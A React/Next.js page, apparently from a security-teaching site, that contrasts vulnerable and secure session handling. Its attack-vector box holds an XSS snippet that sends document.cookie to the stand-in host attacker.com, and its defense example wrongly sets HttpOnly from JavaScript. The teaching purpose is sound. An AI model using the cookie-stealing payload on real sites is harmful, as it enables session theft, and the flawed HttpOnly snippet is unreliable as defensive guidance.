"use client";

import { useState, useEffect } from "react";
import Link from "next/link";

export default function SessionHijackingPage() {
  const [sessionId, setSessionId] = useState("");
  const [secureSessionId, setSecureSessionId] = useState("");

  useEffect(() => {
    // Simulate session creation
    setSessionId(Math.random().toString(36).substring(7));
    setSecureSessionId(crypto.randomUUID());
  }, []);

  return (
    <div className="min-h-screen bg-gradient-to-br from-gray-900 via-gray-800 to-gray-900 text-white p-8">
      <Link
        href="/"
        className="inline-block mb-6 text-blue-400 hover:text-blue-300"
      >
        ← Back to Home
      </Link>

      <div className="max-w-4xl mx-auto">
        <h1 className="text-4xl font-bold mb-4">Session Hijacking</h1>
        <p className="text-gray-300 mb-8">
          Session hijacking occurs when an attacker steals a user's session
          token to impersonate them.
        </p>

        <div className="grid md:grid-cols-2 gap-6">
          {/* Vulnerable Version */}
          <div className="bg-red-900/20 border border-red-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-red-400">
              ❌ Vulnerable Session
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">
                Session ID (visible in URL):
              </p>
              <code className="text-sm break-all text-red-400">
                http://site.com/dashboard?sessionId={sessionId}
              </code>
            </div>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">
                Cookie (no secure flags):
              </p>
              <code className="text-xs break-all">
                sessionId={sessionId}; Path=/
              </code>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-red-400 mb-2">Attack vectors:</p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// 1. Session ID in URL
// Attacker can steal from:
// - Browser history
// - Referer headers
// - Server logs
// - Shared links

// 2. XSS Attack
<script>
  fetch('attacker.com?cookie=' + 
    document.cookie)
</script>

// 3. Network Sniffing (HTTP)
// Session sent over unencrypted connection

// 4. Session Fixation
// Attacker sets known session ID,
// waits for victim to login`}
              </code>
            </div>
          </div>

          {/* Secure Version */}
          <div className="bg-green-900/20 border border-green-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-green-400">
              ✅ Secure Session
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">Secure Session ID:</p>
              <code className="text-xs break-all text-green-400">
                {secureSessionId}
              </code>
            </div>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">
                Cookie (with secure flags):
              </p>
              <code className="text-xs break-all">
                sessionId={secureSessionId}; Path=/; HttpOnly; Secure;
                SameSite=Strict
              </code>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-green-400 mb-2">
                Defense mechanisms:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// 1. Secure Cookie Flags
document.cookie = 
  'sessionId=' + id + 
  '; HttpOnly' +      // No JS access
  '; Secure' +        // HTTPS only
  '; SameSite=Strict' // CSRF protection

// 2. Regenerate Session After Login
session.regenerate()

// 3. Session Timeout
if (Date.now() - session.lastActivity > MAX_AGE) {
  session.destroy()
}

// 4. IP Binding (optional)
if (session.ip !== request.ip) {
  session.destroy()
}

// 5. User Agent Validation
if (session.userAgent !== request.userAgent) {
  session.destroy()
}

// 6. Cryptographically Random IDs
const sessionId = crypto.randomUUID()`}
              </code>
            </div>
          </div>
        </div>

        {/* Additional Information */}
        <div className="mt-8 bg-gray-800/50 border border-gray-700 rounded-lg p-6">
          <h3 className="text-xl font-bold mb-4">Session Hijacking Methods</h3>
          <ul className="space-y-2 text-gray-300">
            <li>
              <strong>Session Sniffing:</strong> Capturing session tokens over
              network
            </li>
            <li>
              <strong>Session Fixation:</strong> Forcing user to use known
              session ID
            </li>
            <li>
              <strong>XSS:</strong> Stealing session cookie via JavaScript
            </li>
            <li>
              <strong>MITM:</strong> Intercepting session during transmission
            </li>
            <li>
              <strong>Brute Force:</strong> Guessing weak session IDs
            </li>
          </ul>

          <h3 className="text-xl font-bold mb-4 mt-6">Best Practices</h3>
          <ul className="space-y-2 text-gray-300">
            <li>✓ Use HttpOnly and Secure cookie flags</li>
            <li>✓ Implement session timeout and absolute timeout</li>
            <li>✓ Regenerate session ID after authentication</li>
            <li>✓ Use cryptographically random session IDs</li>
            <li>✓ Never pass session ID in URL parameters</li>
            <li>✓ Implement HTTPS everywhere</li>
            <li>✓ Bind sessions to IP address (with caution)</li>
            <li>✓ Monitor for concurrent sessions</li>
            <li>✓ Implement logout functionality that destroys session</li>
            <li>✓ Use SameSite cookie attribute</li>
          </ul>
        </div>
      </div>
    </div>
  );
}
